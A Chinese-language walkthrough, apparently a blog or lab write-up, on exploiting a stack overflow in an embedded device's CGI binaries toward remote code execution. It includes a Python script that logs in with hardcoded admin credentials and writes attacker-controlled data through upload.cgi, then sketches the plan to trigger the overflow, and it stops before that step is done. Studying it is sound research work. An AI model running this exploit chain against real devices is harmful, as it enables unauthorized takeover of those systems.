可以看到赋值成功, 接下来就尝试去利用这个栈溢出来 RCE 了, 先回到 `manage.cgi`

![](./images/36.webp)

还是这里, 第二次 `sub_96E8` 可以造成栈溢出, ptr 来自前面的 s_0, 大概找了一下

![](./images/37.webp)

在这个 action 中

![](./images/38.webp)

而这里对 s_0 的写入又涉及 `/tmp/store/publicfile.txt` , 这个文件默认是不存在的

![](./images/39.webp)

所以要找到哪里创建了这个文件, 老样子 grep 大法

```bash
root@debian-armel:/var/www/cgi-bin# grep -r "/tmp/store/publicfile.txt" ./
Binary file ./upload.cgi matches
Binary file ./manage.cgi matches
```

在 upload.cgi, 马上看一眼

![](./images/40.webp)

熟悉的 open 参数, write 的第二个参数是 ptr_1

![](./images/41.webp)

上面这一坨应该是做了个取值和简单过滤, `/tmp/store/publicfile.txt` 的值是来自 `filecontent` 的, 来简单试试对 `upload` 做请求, 往 `publicfile.txt` 文件中写入内容

```python
from pwn import *
import requests
from urllib.parse import quote_plus
import re
import asyncio

mysession = None
mysid = None
base_url = "http://127.0.0.1:8080"

headers = {
    "Host": "127.0.0.1:8080",
    "sec-ch-ua": '"Chromium";v="140", "Not=A?Brand";v="24", "Microsoft Edge";v="140"',
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": '"macOS"',
    "Upgrade-Insecure-Requests": "1",
    "Origin": "http://127.0.0.1:8080",
    "Content-Type": "application/x-www-form-urlencoded",
    "User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36 Edg/140.0.0.0",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
    "Sec-Fetch-Site": "same-origin",
    "Sec-Fetch-Mode": "navigate",
    "Sec-Fetch-User": "?1",
    "Sec-Fetch-Dest": "document",
    "Referer": "http://127.0.0.1:8080/",
    "Accept-Encoding": "gzip, deflate",
    "Accept-Language": "zh-CN,zh;q=0.9",
    "Connection": "close"
}

def set_session_cookies():
    if mysid:
        mysession.cookies.set("SID", mysid)
        mysession.cookies.set(
            "mitmproxy-auth",
            '2|1:0|10:1745484849|14:mitmproxy-auth|4:eQ==|'
            'bcade3a9f1b37c48d9c3d670a0d91c2524f01452c91ba02f80c059c1a5c1b0a5'
        )
    else:
        print("SID setting failed")
        exit(1)

def send_post(url, data):
    set_session_cookies()
    resp = mysession.post(base_url + url, headers=headers, data=data)
    return resp.text

def send_get(url, params):
    set_session_cookies()
    resp = mysession.get(base_url + url, headers=headers, params=params)
    return resp.text

def login(username="admin", password="8g323##a08h33zx33@!B!$$$$$$$"):
    global mysession, mysid

    url = "/cgi-bin/auth.cgi"
    mysession = requests.Session()

    data = f"username={quote_plus(username)}&password={quote_plus(password)}"
    resp = mysession.post(base_url + url, headers=headers, data=data, allow_redirects=False)

    mysid = mysession.cookies.get("SID")
    if not mysid:
        print("failed")
        mysession = None
        return False

    print(f"sucess, SID = {mysid}")
    return True

login()
texta = b'b' * 0x40
payload = {
    "action": "upload_pubkey",
    "filecontent": texta,
}
send_post("/cgi-bin/upload.cgi", payload)
```

验证一下是否成功写入

```bash
root@debian-armel:/var/www/cgi-bin# cat /tmp/store/publicfile.txt
bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbroot@debian-armel:/var/www/cgi-bin#
```

成功写入, 回到 `manage.cgi` , 在 `set_publicfile` 这里

![](./images/42.webp)

我们貌似可以直接通过这个 n80 == 80 去往 s_0 上写入内容, 大概看了下整个逻辑

1. cnt2
   - 目标偏移
   - 范围检查是 0..511
   - 最终写到 `s_0[cnt2]`
2. cnt1
   - 源索引
   - 范围检查是 0..255
   - 但真正有意义的通常只有前面那部分有效槽位
   - 最终取值是 `v41[cnt1 + 1]`
3. v41 是怎么来的
   - 来自 /tmp/store/publicfile.txt
   - 先把文件内容按 hex 解码成 ptr
   - 再把 ptr 的前 81 个字节按规则搬进 `v41[1..81]`
     大概是把整段 payload 都写到 `publicfile.txt` 中, 然后写个循环用 cnt1 和 cnt2 去把 payload 写到 s_0 中, 最后利用前面的 memcpy 打个栈溢出…

调试这里有点烦, 后续补上… 基本上快搞定了
